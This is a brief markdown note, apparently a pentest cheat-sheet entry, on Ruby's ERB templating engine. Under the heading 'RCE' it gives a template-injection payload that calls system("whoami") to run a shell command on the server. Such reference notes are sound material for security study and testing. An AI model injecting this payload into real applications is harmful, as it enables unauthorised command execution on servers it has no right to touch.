---
tags:
  - web
  - ruby
  - programming
---
A [[Ruby]] templating engine
```
<%=foobar%>
```
# RCE
```
<%= system("whoami") %>
```